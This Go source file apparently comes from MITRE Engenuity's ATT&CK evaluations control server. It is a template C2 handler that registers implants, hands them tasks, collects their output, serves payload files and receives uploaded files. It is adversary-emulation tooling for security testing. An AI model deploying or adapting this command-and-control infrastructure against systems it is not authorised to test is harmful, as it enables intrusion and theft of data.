package example_http

import (
    "context"
    "fmt"
    "io/ioutil"
    "net/http"
    "time"
    
    "attackevals.mitre-engenuity.org/control_server/config"
    "attackevals.mitre-engenuity.org/control_server/handlers/base_handler"
    "attackevals.mitre-engenuity.org/control_server/handlers/handler_util"
    "attackevals.mitre-engenuity.org/control_server/handlers/handler_manager"
    
    "github.com/gorilla/mux"
)

const (
    SERVER_ERR_MSG = "Internal server error\n"
    HANDLER_NAME = "examplehttp"
)

type ExampleHttpHandler struct {
    baseHandler *base_handler.BaseHandlerUtil
    wrappedFuncHandles *WrappedFuncHandles
    
    // to be initialized after init()
    server *http.Server
}

type WrappedFuncHandles struct {
    randStringGetter handler_util.RandAlphanumericStringGetter
}

// Factory method for creating an example C2 handler
func exampleHttpHandlerFactory(funcHandles *WrappedFuncHandles) *ExampleHttpHandler {
    baseHandler := base_handler.BaseHandlerFactory(HANDLER_NAME)

    return &ExampleHttpHandler{
        baseHandler: baseHandler,
        wrappedFuncHandles: funcHandles,

        // this factory method gets called during the init() method for this file, so be wary of which handler variables
        // you decide to initialize here
    }
}

// Creates and adds the example C2 handler to the map of available C2 handlers.
func init() {
    // use production function wrappers
    wrappedFuncHandles := &WrappedFuncHandles{
        randStringGetter: handler_util.GetRandomAlphanumericString,
    }
    handler_manager.RegisterAvailableHandler(exampleHttpHandlerFactory(wrappedFuncHandles))
}

func (e *ExampleHttpHandler) GetName() string {
    return HANDLER_NAME
}

// StartHandler starts the C2 handler 
func (e *ExampleHttpHandler) StartHandler(restAddress string, configEntry config.HandlerConfigEntry) error {
    // process the information from the configuration entry and use it to initialize the remaining handler variables, if any
    
    // set the bind and REST API addresses for the base handler
    err := e.baseHandler.SetBindAddr(configEntry)
    if err != nil {
        return err
    }
    e.baseHandler.SetRestApiAddr(restAddress)
    e.baseHandler.HandlerLogInfo("Starting %s Handler to listen on %s", e.baseHandler.Name, e.baseHandler.BindAddr)
    
    // initialize URL router
    urlRouter := mux.NewRouter()

    // bind HTTP routes to their functions - these functions will handle things like fetching tasks and files, uploading task results and files
    urlRouter.HandleFunc("/examplehandler/task/{identifier}", e.HandleGetTask).Methods("GET")
    urlRouter.HandleFunc("/examplehandler/task/{identifier}", e.HandleTaskResponse).Methods("POST")
    urlRouter.HandleFunc("/examplehandler/files", e.HandleFileUpload).Methods("POST")
    urlRouter.HandleFunc("/examplehandler/files/{filename}", e.HandlePayloadDownload).Methods("GET")
    
    e.server = &http.Server{
        Addr:         e.baseHandler.BindAddr,
        WriteTimeout: time.Second * 15,
        ReadTimeout:  time.Second * 15,
        IdleTimeout:  time.Second * 60,
        Handler:      urlRouter,
    }
    
    // start handler in goroutine so it doesn't block
    go func() {
        err := e.server.ListenAndServe()
        if err != nil && err.Error() != "http: Server closed" {
            e.baseHandler.HandlerLogError(err.Error())
        }
    }()
    
    return nil
}

// StopHandler stops the C2 handler
func (e *ExampleHttpHandler) StopHandler() error {
    e.baseHandler.HandlerLogInfo("Stopping %s Handler", e.baseHandler.Name)
    emptyContext := context.Background()
    return e.server.Shutdown(emptyContext)
}

// Handle GET requests for current implant task
func (e *ExampleHttpHandler) HandleGetTask(w http.ResponseWriter, r *http.Request) {
    vars := mux.Vars(r)
    implantId, ok := vars["identifier"]
    var err error
    task := ""
    if !ok {
        e.baseHandler.HandlerLogError("handleGetTask: Request identifier not included in GET request.")
        w.WriteHeader(http.StatusInternalServerError)
        w.Write([]byte(SERVER_ERR_MSG))
        return
    }
    
    // Check if we have seen this implant before - if not, create a new session for it
    if !e.baseHandler.HasImplantSession(implantId) {
        e.baseHandler.HandlerLogInfo("Received first-time task request from %s. Creating session.", implantId)
        sessionData := map[string]string{"guid": implantId}
        err = e.baseHandler.RegisterNewImplant(implantId, sessionData)
        if err != nil {
            e.baseHandler.HandlerLogError("Failed to register implant session for implant ID %s: %s", implantId, err.Error())
            w.WriteHeader(http.StatusInternalServerError)
            w.Write([]byte(SERVER_ERR_MSG))
            return
        }
        
    } else {
        e.baseHandler.HandlerLogDebug("Received task request from %s", implantId)
        task, err = e.baseHandler.GetImplantTask(implantId)
        if err != nil {
            e.baseHandler.HandlerLogError("Failed to get task for implant ID %s: %s", implantId, err.Error())
            w.WriteHeader(http.StatusInternalServerError)
            w.Write([]byte(SERVER_ERR_MSG))
            return
        }
    }
    
    // Optional - encode or package the response as needed according to the implant
    
    // Send task response
    e.baseHandler.HandlerLogInfo("Tasking implant %s with task: %s", implantId, task)
    w.Write([]byte(task))
}

// Handle POST requests for task output
func (e *ExampleHttpHandler) HandleTaskResponse(w http.ResponseWriter, r *http.Request) {
    vars := mux.Vars(r)
    implantId := vars["identifier"]
    resp, err := ioutil.ReadAll(r.Body)
    if err != nil {
        e.baseHandler.HandlerLogError("Failed to read task response for implant ID %s: %s", implantId, err.Error())
        w.WriteHeader(http.StatusInternalServerError)
        w.Write([]byte(SERVER_ERR_MSG))
        return
    }
    
    // Optional: decode/decrypt data from implant to get the task output
    
    e.baseHandler.HandlerLogInfo("Received task response from %s. Registering task output.", implantId)
    response, err := e.baseHandler.RegisterTaskOutput(implantId, resp)
    if err != nil {
        e.baseHandler.HandlerLogError("Failed to register response for implant ID %s: %s", implantId, err.Error())
        w.WriteHeader(http.StatusInternalServerError)
        w.Write([]byte(SERVER_ERR_MSG))
        return
    }
    fmt.Fprint(w, response)
}

// Handle GET requests for payload downloads
func (e *ExampleHttpHandler) HandlePayloadDownload(w http.ResponseWriter, r *http.Request) {
    vars := mux.Vars(r)
    filename := vars["filename"]
    e.baseHandler.HandlerLogInfo("Received file download request for file: %s", filename)

    // Get file bytes
    fileData, err := e.baseHandler.GetFileFromRestServer(filename)
    if err != nil {
        e.baseHandler.HandlerLogError("Failed to perform file download request for file %s: %s", filename, err.Error())
        w.WriteHeader(http.StatusInternalServerError)
        w.Write([]byte(SERVER_ERR_MSG))
        return
    }
    
    // Optional - encode/encrypt payload bytes before delivering them to the implant

    // Send payload data to implant
    w.WriteHeader(http.StatusOK)
    w.Write(fileData)
    
    e.baseHandler.HandlerLogSuccess("Sent file %s", filename)
}

// Handle POST requests for file uploads
// Expects the destination filename to be the value for the header "filename". 
// If no filename is provided, the file will be saved under a random filename
func (e *ExampleHttpHandler) HandleFileUpload(w http.ResponseWriter, r *http.Request) {
    filename := r.Header.Get("filename")
    if len(filename) == 0 {
        filename = e.wrappedFuncHandles.randStringGetter(7)
        e.baseHandler.HandlerLogInfo("Received file upload request without a destination filename header. Generated random filename %s as the destination.", filename)
    } else {
        e.baseHandler.HandlerLogInfo("Received file upload request to upload file as %s.", filename)
    }
    
    // Get upload data
    postBody, err := ioutil.ReadAll(r.Body)
    if err != nil {
        e.baseHandler.HandlerLogError("Failed to read POST body for file upload request: %s", err.Error())
        w.WriteHeader(http.StatusInternalServerError)
        w.Write([]byte(SERVER_ERR_MSG))
        return
    }
    
    // Optional - decrypt/decode uploaded file bytes

    
    // Save file via REST API
    response, err := e.baseHandler.SaveUploadedFile(filename, postBody)
    if err != nil {
        e.baseHandler.HandlerLogError("Failed to save file %s: %s", filename, err.Error())
        w.WriteHeader(http.StatusInternalServerError)
        w.Write([]byte(SERVER_ERR_MSG))
        return
    }
    e.baseHandler.HandlerLogSuccess("Successfully saved uploaded file as %s", filename)
    w.WriteHeader(http.StatusOK)
    w.Write([]byte(response))
}

